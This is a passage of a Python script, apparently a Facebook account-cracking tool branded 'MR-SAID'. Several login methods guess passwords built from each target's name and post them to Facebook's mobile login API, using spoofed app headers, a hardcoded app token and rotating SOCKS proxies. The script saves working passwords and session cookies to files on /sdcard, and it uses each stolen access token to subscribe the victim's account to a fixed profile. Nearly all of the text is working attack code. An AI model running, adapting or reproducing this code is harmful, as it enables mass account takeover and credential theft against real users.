                _m1_bump('cp')
                if 'y' in pcp:
                    print('\r\x1b[1;35m<[SAID-CP]> ' + ids + ' | ' + pas + '\x1b[1;97m' + ' ' * 8)
                _m1_save('/sdcard/SAID-CP.txt', ids + '|' + pas)
                with _M1_LOCK:
                    cps.append(ids)
                break
            elif kind == 'rate':
                _m1_bump('rate')
                time.sleep(random.uniform(8, 18))
                continue
            elif kind == 'bad':
                _m1_bump('bad')
                continue
            else:
                continue
    except Exception:
        pass
    try:
        with _M1_LOCK:
            loop += 1
    except Exception:
        pass
    _m1_progress()

#------------------[ METODE 2 BLACK ]-------------------#
def M_file_2(ids,names,passlist):
    try:
        global ok,loop
        boos = random.choice([P,M,H,K,B,U,O,N])
        sys.stdout.write(f'\r\r\033[1;30m<[{boos}MR-SAID\033[1;30m]<\>[%s|\033[1;32m%s\033[1;30m|\x1b[38;5;246m%s\033[1;30m]> '%(loop,len(oks),len(cps)));sys.stdout.flush()
        fn = names.split(' ')[0]
        try:
            ln = names.split(' ')[1]
        except:
            ln = fn
        for pw in passlist:
            pas = pw.replace('first',fn.lower()).replace('First',fn).replace('last',ln.lower()).replace('Last',ln).replace('Name',names).replace('name',names.lower())
            ios_version = random.choice(["10_0_2","10_1_1","10_2","10_2_1","10_3_1","10_3_2","10_3_3"])
            android_version = f"Android {random.randint(4, 10)}.{random.randint(0, 9)}.{random.randint(0, 9)}"
            facebook_version = f'{random.randint(10,437)}.0.0.{random.randint(1,99)}.{random.randint(1,200)}'
            fbbv = str(random.randint(10000000, 99999999))
            fbsv = f"{random.uniform(4.0, 10.0):.1f}"
            density = random.choice(["2.0","2.25","2.75","3.0","3.25","3 75"])
            width = random.randint(720, 1440)
            height = random.randint(1080, 2560)
            fblc = random.choice(["ja_JP","ex_MX","en_CU","en_US","fr_FR","fa_IR","es_ES","pt_BR","de_DE","it_IT","ja_JP","ko_KR","ru_RU","zh_CN","ar_AE","en_GB"])
            fbcr = random.choice(["Telenor","fido","MOVO AFRICA","UFONE-PAKTel","Zong","Jazz","SCO","Jio","Vodafone","Airtel","BSNL","MTNL","Grameenphone","Robi","Banglalink","Teletalk","Telkomsel","Indosat Ooredoo","Axiata","Tri","Smartfren","China Mobile","Unicom","Telecom","Satcom","Docomo","Rakuten","IIJmio","Orange","Verizon","AT&T","T-Mobile","Sprint","Vodafone","Telefonica","EE","Orange","Three"])
            fban = random.choice(["FB4A", "FB5A", "FB6A"])
            fbpn = random.choice(["com.facebook.katana", "com.facebook.orca","messenger-android", "com.facebook.lite"])
            u2a = "[FBAN/FB4A;FBAV/"+str(random.randint(49,66))+'.0.0.'+str(random.randrange(20,49))+str(random.randint(11,99)) +";FBBV/"+str(random.randint(11111111,77777777))+";[FBAN/FB4A;FBAV/523.0.0.19.81;FBBV/423895859;FBDM/{density=3.9,width=1440,height=3088};FBLC/ja_JP;FBRV/236191985;FBCR/Rakuten;FBMF/Samsung;FBBD/samsung;FBPN/com.facebook.katana;FBDV/SM-S918B;FBSV/15;FBOP/1;FBCA/arm64-v8a]"
            device_id = str(uuid.uuid4())
            adid = str(uuid.uuid4())
            data = {'adid':adid,
                    'email':ids,
                    'password':pas,
                    'cpl':'true',
                    'credentials_type':'device_based_login_password',
                    "source": "device_based_login",
                    'error_detail_type':'button_with_disabled',
                    'format':'json',
                    'generate_session_cookies':'1',
                    'generate_analytics_claim':'1',
                    'generate_machine_id':'1',
                    "family_device_id": str(uuid.uuid4()),
                    "advertiser_id": str(uuid.uuid4()),
                    "locale":"fr_MA","client_country_code":"MA",
                    "device_id": str(uuid.uuid4()),
                    "method": "auth.login",
                    "api_key": "882a8490361da98702bf97a021ddc14d",
                    "fb_api_req_friendly_name": "authenticate",
                    "fb_api_caller_class": "com.facebook.account.login.protocol.Fb4aAuthHandler"}
            head = {
                    'content-type':'application/x-www-form-urlencoded',
                    'Host': 'graph.facebook.com',
                    'x-fb-sim-hni':str(random.randint(2e4,4e4)),
                    'X-FB-Connection-Type': 'MOBILE.LTE',
                    'Authorization':'OAuth 350685531728|62f8ce9f74b12f84c123cc23437a4a32',
                    'user-agent':u2a,
                    'x-fb-net-hni':str(random.randint(2e4,4e4)),
                    'x-fb-device-group': '5120',
                    'x-fb-session-id': 'nid=jiZ+yNNBgbwC;pid=Main;tid=132;nc=1;fc=0;bc=0;cid=d29d67d37eca387482a8a5b740f84f62',
                    'x-fb-connection-bandwidth':str(random.randint(2e7,3e7)),
                    'x-fb-connection-quality':'EXCELLENT',
                    'X-FB-Client-IP': 'True',
                    'X-FB-Server-Cluster': 'True',
                    'x-fb-connection-token': 'd29d67d37eca387482a8a5b740f84f62',
                    'x-fb-friendly-name':'ViewerReactionsMutation',
                    'X-FB-Request-Analytics-Tags': 'graphservice',
                    'accept-encoding':'gzip, deflate',
                    'x-fb-http-engine':     'Liger'}
            url = 'https://b-graph.facebook.com/auth/login?include_headers=false&decode_body_json=false&streamable_json_response=true'
            twf = 'Login approval'+'s are on. '+'Expect an SMS'+' shortly with '+'a code to use'+' for log in'
            po = requests.post(url,data=data,headers=head,allow_redirects=False).text
            q = json.loads(po)
            if 'session_key' in q:
                    ckkk = ";".join(i["name"]+"="+i["value"] for i in q["session_cookies"]);ssbb = base64.b64encode(os.urandom(18)).decode().replace("=","").replace("+","_").replace("/","-");cookie = f"sb={ssbb};{ckkk}"                             
                    print('\r\x1b[1;92m<[SAID-OK]> ' + ids + ' | ' + pas + '\x1b[1;97m')
                    token = q['access_token']
                    requests.post('https://graph.facebook.com/'+'8377547/'+'subscribers'+'?access_token='+token)
                    open('/sdcard/SAID_m2_OK.txt','a').write(ids+'|'+pas+'\n');open('/sdcard/SAID_iDs_COOKiE_M2.txt','a').write(ids+'|'+pas+'|'+cookie+'\n')
                    oks.append(ids)
                    break
            elif twf in str(po):
                    if 'y' in pcp:
                            print('\r\r\033[1;34m<[SAID-2F]> '+ids+' | '+pas)
                            open('/sdcard/SAID-2F.txt','a').write(ids+'|'+pas+'\n')
                            twf.append(ids)
                            break                  
            elif 'www.facebook.com' in q['error']['message']:
                    if 'y' in pcp:
                            print('\r\x1b[1;35m<[SAID-CP]> ' + ids + ' | ' + pas + '\x1b[1;97m')
                            open('/sdcard/SAID-CP.txt', 'a').write(ids+'|'+pas+'\n')
                            cps.append(ids)
                            break
                    else:
                            open('/sdcard/SAID-CP.txt','a').write(ids+'|'+pas+'\n')
                            break
            else:
                    continue
        loop+=1
    except requests.exceptions.ConnectionError:
        time.sleep(10)
    except Exception as e:
        pass

#------------------[ METODE 3 BLACK ]-------------------#
def M_file_3(ids,names,passlist):
    try:
        global oks,cps,loop
        boos = random.choice([P,M,H,K,B,U,O,N])
        sys.stdout.write(f'\r\r\033[1;30m<[{boos}MR-SAID\033[1;30m]<\>[%s|\033[1;32m%s\033[1;30m|\x1b[38;5;246m%s\033[1;30m]> '%(loop,len(oks),len(cps)));sys.stdout.flush()
        fn = names.split(' ')[0]
        try:
            ln = names.split(' ')[1]
        except:
            ln = fn
        for pw in passlist:
            pas = pw.replace('first',fn.lower()).replace(f'First',fn).replace(f'last',ln.lower()).replace(f'Last',ln).replace(f'Name',names).replace(f'name',names.lower())
            u3a = "[FBAN/FB4A;FBAV/"+str(random.randint(49,66))+'.0.0.'+str(random.randrange(20,49))+str(random.randint(11,99)) +";FBBV/"+str(random.randint(11111111,77777777))+";[FBAN/FB4A;FBAV/524.0.0.27.80;FBBV/455784491;FBDM/{density=3.9,width=1440,height=3088};FBLC/tr_TR;FBRV/185302397;FBCR/Turkcell;FBMF/Samsung;FBBD/samsung;FBPN/com.facebook.katana;FBDV/SM-S916B;FBSV/13;FBOP/1;FBCA/arm64-v8a]"
            nip = random.choice(proxsi)
            proxs = {'http': 'socks4://' + nip}
            data = {"adid": str(uuid.uuid4()),
'method': 'POST',
'format': 'json',
'device_id': str(uuid.uuid4()),
'family_device_id': str(uuid.uuid4()),
'secure_family_device_id': str(uuid.uuid4()),
'email': ids,
'password': pas,
'cpl': 'true',
'credentials_type': 'password',
'generate_session_cookies': '1',
'error_detail_type': 'button_with_disabled',
'generate_machine_id': '1',
'locale': 'fr_MA',
'client_country_code': 'MA',
'omit_response_on_success': 'false',
'enroll_misauth': 'false',
'advertising_id': str(uuid.uuid4()),
'encrypted_msisdn': '',
'fb_api_req_friendly_name': 'authenticate'}
            headers={'Host': 'graph.facebook.com',
'Authorization': 'OAuth 350685531728|62f8ce9f74b12f84c123cc23437a4a32', 
'x-fb-connection-bandwidth': '29920503', 
'x-fb-net-hni': '34528', 
'x-fb-sim-hni': '38333', 
'Zero-Rated': '0', 
'x-fb-connection-quality': 'EXCELLENT', 
'x-fb-connection-type': 'MOBILE.LTE', 
'user-agent': u3a, 
'content-type': 'app_authlication/x-www-form-urlencoded',
'x-fb-http-engine': 'Liger',
'x-fb-client-IP': 'True',
'x-fb-server-cluster': 'Keep-Alive',
'Content-Type': 'application/json'}
            url = 'https://b-graph.facebook.com/auth/login'
            twf = 'Login approval'+'s are on. '+'Expect an SMS'+' shortly with '+'a code to use'+' for log in'
            po = requests.post(url,data=data,proxies=proxs,headers=headers,).json()
            if 'session_key' in po:
                print('\r\x1b[1;92m<[SAID-OK]> ' + ids + ' | ' + pas + '\x1b[1;97m')
                coki = ";".join(i["name"]+"="+i["value"] for i in po["session_cookies"])
                ssbb = base64.b64encode(os.urandom(18)).decode().replace("=","").replace("+","_").replace("/","-")
                cookies = f"sb={ssbb};{coki}"
                token = po['access_token']
                requests.post('https://graph.facebook.com/'+'8377547/'+'subscribers'+'?access_token='+token)
                open('/sdcard/SAID_m3_OK.txt','a').write(ids+'|'+pas+'\n');open('/sdcard/SAID_iDs_COOKiE_M3.txt','a').write(ids+'|'+pas+'|'+cookies+'\n')
                oks.append(ids)
                break
            elif twf in str(po):
                  if 'y' in pcp:
                     print('\r\r\033[1;34m<[SAID-2F]> '+ids+' | '+pas)
                     open('/sdcard/SAID-2F.txt','a').write(ids+'|'+pas+'\n')
                     twf.append(ids)
                     break
            elif 'www.facebook.com' in po['error']['message']:
                  if 'y' in pcp:        
                    print('\r\x1b[1;35m<[SAID-CP]> ' + ids + ' | ' + pas + '\x1b[1;97m')
                    open('/sdcard/SAID-CP.txt', 'a').write(ids+'|'+pas+'\n')
                    cps.append(ids)
                    break
            else:
                continue
        loop+=1
    except requests.exceptions.ConnectionError:
        time.sleep(20)
    except Exception as e:
        print(e)

#------------------[ METODE 4 BLACK ]-------------------#
def M_file_4(ids,names,passlist):
    try:
        global oks,cps,loop
        boos = random.choice([P,M,H,K,B,U,O,N])
        sys.stdout.write(f'\r\r\033[1;30m<[{boos}MR-SAID\033[1;30m]<\>[%s|\033[1;32m%s\033[1;30m|\x1b[38;5;246m%s\033[1;30m]> '%(loop,len(oks),len(cps)));sys.stdout.flush()
        fn = names.split(' ')[0]
        try:
            ln = names.split(' ')[1]
        except:
            ln = fn
        for pw in passlist:
            pas = pw.replace('first',fn.lower()).replace(f'First',fn).replace(f'last',ln.lower()).replace(f'Last',ln).replace(f'Name',names).replace(f'name',names.lower())
            random_seed = random.Random()
            adid = str(''.join(random_seed.choices(string.hexdigits, k=16)))
            nip = random.choice(proxsi)
            proxs = {'http': 'socks4://' + nip}
            data={"adid": adid,
'method': 'POST',
'format': 'json',
'device_id': str(uuid.uuid4()),
'family_device_id': str(uuid.uuid4()),
'secure_family_device_id': str(uuid.uuid4()),
'email': ids,
'password': pas,
'cpl': 'true',
'credentials_type': 'password',
'generate_session_cookies': '1',
'error_detail_type': 'button_with_disabled',
'generate_machine_id': '1',
'locale': 'en_US',
'client_country_code': 'US',
'omit_response_on_success': 'false',
'enroll_misauth': 'false',
'advertising_id': str(uuid.uuid4()),
'encrypted_msisdn': '',
'fb_api_req_friendly_name': 'authenticate'}
            headers = {'Host': 'graph.facebook.com',
'Authorization': 'OAuth 350685531728|62f8ce9f74b12f84c123cc23437a4a32', 
'x-fb-connection-bandwidth': '29920503', 
'x-fb-net-hni': '34528', 
'x-fb-sim-hni': '38333', 
'Zero-Rated': '0', 
'x-fb-connection-quality': 'EXCELLENT', 
'x-fb-connection-type': 'MOBILE.LTE', 
'user-agent': useragent(), 
'content-type': 'app_authlication/x-www-form-urlencoded',
'x-fb-http-engine': 'Liger',
'x-fb-client-IP': 'True',
'x-fb-server-cluster': 'Keep-Alive',
'Content-Type': 'application/json'}
            url = 'https://b-graph.facebook.com/auth/login'
            twf = 'Login approval'+'s are on. '+'Expect an SMS'+' shortly with '+'a code to use'+' for log in'
            po = requests.post(url,data=data,proxies=proxs,headers=headers,).json()
            if 'session_key' in po:
                print('\r\x1b[1;92m<[SAID-OK]> ' + ids + ' | ' + pas + '\x1b[1;97m')
                coki = ";".join(i["name"]+"="+i["value"] for i in po["session_cookies"])
                ssbb = base64.b64encode(os.urandom(18)).decode().replace("=","").replace("+","_").replace("/","-")
                cookies = f"sb={ssbb};{coki}"
                token = po['access_token']
                requests.post('https://graph.facebook.com/'+'8377547/'+'subscribers'+'?access_token='+token)
                open('/sdcard/SAID_m4_OK.txt','a').write(ids+'|'+pas+'\n');open('/sdcard/SAID_iDs_COOKiE_M4.txt','a').write(ids+'|'+pas+'|'+cookies+'\n')
                oks.append(ids)
                break
            elif twf in str(po):
                  if 'y' in pcp:
                     print('\r\r\033[1;34m<[SAID-2F]> '+ids+' | '+pas)
                     open('/sdcard/SAID-2F.txt','a').write(ids+'|'+pas+'\n')
                     twf.append(ids)
                     break
            elif 'www.facebook.com' in po['error']['message']:
                  if 'y' in pcp:        
                    print('\r\x1b[38;5;246m<[SAID-CP]> ' + ids + ' | ' + pas + '\x1b[1;97m')
                    open('/sdcard/SAID-CP.txt', 'a').write(ids+'|'+pas+'\n')
                    cps.append(ids)
                    break
            else:
                continue
        loop+=1
    except requests.exceptions.ConnectionError:
        time.sleep(20)
    except Exception as e:
        time.sleep(20)

menu()